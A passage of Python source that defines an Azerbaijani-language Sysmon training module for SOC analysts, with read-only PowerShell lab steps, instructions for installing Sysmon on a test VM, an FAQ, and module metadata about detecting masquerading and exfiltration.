       ("look", "Fayl Microsoft tərəfindən imzalanıb. Bu, adı dəyişdirilmiş LOLBin-in niyə hash/imza ilə tutulmadığını göstərir."),
       ("cmd", "(Get-Item C:\\Windows\\System32\\certutil.exe).VersionInfo.OriginalFilename")),
      "Fayl adından asılı olmayan daxili ad (OriginalFilename), SHA256 və imza statusu.",
      ("curl.exe-nin OriginalFilename-ini oxudum", "SHA256 hash-ini aldım", "İmza statusunu yoxladım"),
      "Faylı başqa adla kopyalayıb yoxlamağa ehtiyac yoxdur; OriginalFilename-in faylın içində olduğunu bilmək kifayətdir."),
    X("x2", "PowerShell", "Kompüterinizdə Sysmon varmı?",
      ("Adi PowerShell. Yalnız oxuyur.",),
      (("cmd", "Get-Service -Name Sysmon* -ErrorAction SilentlyContinue | Select-Object Name, Status, StartType"),
       ("cmd", "Get-WinEvent -ListLog 'Microsoft-Windows-Sysmon/Operational' -ErrorAction SilentlyContinue | Select-Object LogName, RecordCount, MaximumSizeInBytes"),
       ("look", "Xidmət yoxdursa Sysmon quraşdırılmayıb: Windows-un daxili logları ilə müqayisə üçün x3-ə baxın."),
       ("cmd", "Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 20 -ErrorAction SilentlyContinue | Group-Object Id | Select-Object Name, Count"),
       ("look", "Hansı Event ID-lər ən çoxdur? Bu, konfiqurasiyanın nəyi yazdığını göstərir.")),
      "Sysmon xidmətinin və logunun vəziyyəti; varsa son hadisələrin ID paylanması.",
      ("Sysmon xidmətini yoxladım", "Sysmon logunun ölçüsünə baxdım", "Hadisə ID-lərinin paylanmasına baxdım")),
    X("x3", "Sysmon", "Test VM-də Sysmon quraşdırın və öz fəaliyyətinizi izləyin",
      ("Yalnız şəxsi test virtual maşını (iş kompüteri yox). Sysmon Microsoft Sysinternals saytından (learn.microsoft.com/sysinternals) yüklənir. Konfiqurasiya kimi SwiftOnSecurity sysmon-config və ya sysmon-modular istifadə edin.",
       "PowerShell \"Run as administrator\" (VM-də)."),
      (("cmd", "Sysmon64.exe -accepteula -i sysmonconfig.xml"),
       ("cmd", "notepad.exe"),
       ("cmd", "Resolve-DnsName learn.microsoft.com | Out-Null"),
       ("cmd", "Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 30 | Select-Object TimeCreated, Id, @{n='Line';e={($_.Message -split \"`n\")[0..5] -join ' | '}} | Format-List"),
       ("look", "notepad.exe üçün Sysmon 1 (Hashes, ParentImage=powershell.exe) və DNS sorğusu üçün Sysmon 22 tapın."),
       ("cmd", "Sysmon64.exe -c"),
       ("look", "Cari konfiqurasiya: hansı event növləri include/exclude ilə tənzimlənib?")),
      "Öz fəaliyyətiniz üçün Sysmon 1 və 22 hadisələri; konfiqurasiyanın strukturu.",
      ("Sysmon-u VM-də quraşdırdım", "Sysmon 1 və 22 hadisələrini tapdım", "Konfiqurasiyanı oxudum"),
      "İşiniz bitəndə VM-dən silmək üçün: Sysmon64.exe -u. İş kompüterlərində Sysmon yalnız IT/SOC tərəfindən mərkəzi şəkildə quraşdırılır.",
      required=False),
)

FAQ = (
    ("Sysmon antivirus və ya EDR-dirmi?",
     "Xeyr. Sysmon yalnız qeyd edir (FileBlock 27/28 istisna olmaqla) və heç bir analiz etmir. Hadisələri SIEM-də qaydalar və analitiklər qiymətləndirir."),
    ("Sysmon varsa 4688 lazımdırmı?",
     "Bəli. İki mənbə bir-birini tamamlayır və biri söndürüləndə digəri qalır. 4688 həm də Sysmon-un olmadığı hostlarda yeganə proses mənbəyidir."),
    ("Niyə SMB bağlantısında Image \"System\" görünür?",
     "SMB müştərisi Windows kernel-indədir. Bağlantını tələb edən prosesi eyni anda başlayan Sysmon 1 / 4688 ilə tapın."),
    ("Sysmon ötürülən baytları göstərirmi?",
     "Xeyr. Həcm üçün firewall, proxy və ya NetFlow məlumatlarından istifadə edin."),
    ("OriginalFileName boşdursa (\"-\")?",
     "Faylda versiya məlumatı yoxdur. Bu, öz kompilyasiya olunmuş alətlər və zərərli fayllar üçün tez-tez olur (W1-də upd_sync.exe). Tək başına sübut deyil, amma diqqət tələb edir."),
    ("Bu modulda real alətlər işlədilirmi?",
     "Xeyr. Bütün hadisələr sintetikdir; domenlər .example, IP-lər sənədləşdirmə diapazonlarındandır. curl kimi alətlər yalnız logda necə göründüyü baxımından izah olunur."),
)

MODULE = TrackModule(
    key="win-sysmon", num=7, category="execution",
    title="Sysmon", title_az="Sysmon", icon="🔭",
    summary="Sysmon arxitekturası və konfiqurasiyası; Event ID 1, 3, 5, 7, 8, 10, 11, 13, 22, 26; ProcessGuid korrelyasiyası, masquerading (OriginalFileName) və exfiltration-ın aşkarlanması.",
    lessons=LESSONS, faq=FAQ, lab=LAB, soc=SOC, ext=EXT, events=WS_FIN_07_SYSMON,
    real_tools=(
        ("PowerShell", "Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 50", "Son Sysmon hadisələri"),
        ("PowerShell", "(Get-Item <fayl>).VersionInfo.OriginalFilename", "Faylın daxili adı"),
        ("PowerShell", "Get-FileHash <fayl> -Algorithm SHA256", "Hash"),
        ("Sysmon", "Sysmon64.exe -c", "Cari konfiqurasiya (yalnız test VM-də)"),
    ),
    platform=(("Log Explorer: Sysmon hadisələri", "/logs"), ("MITRE ATT&CK: T1036.003", "/mitre")),
)
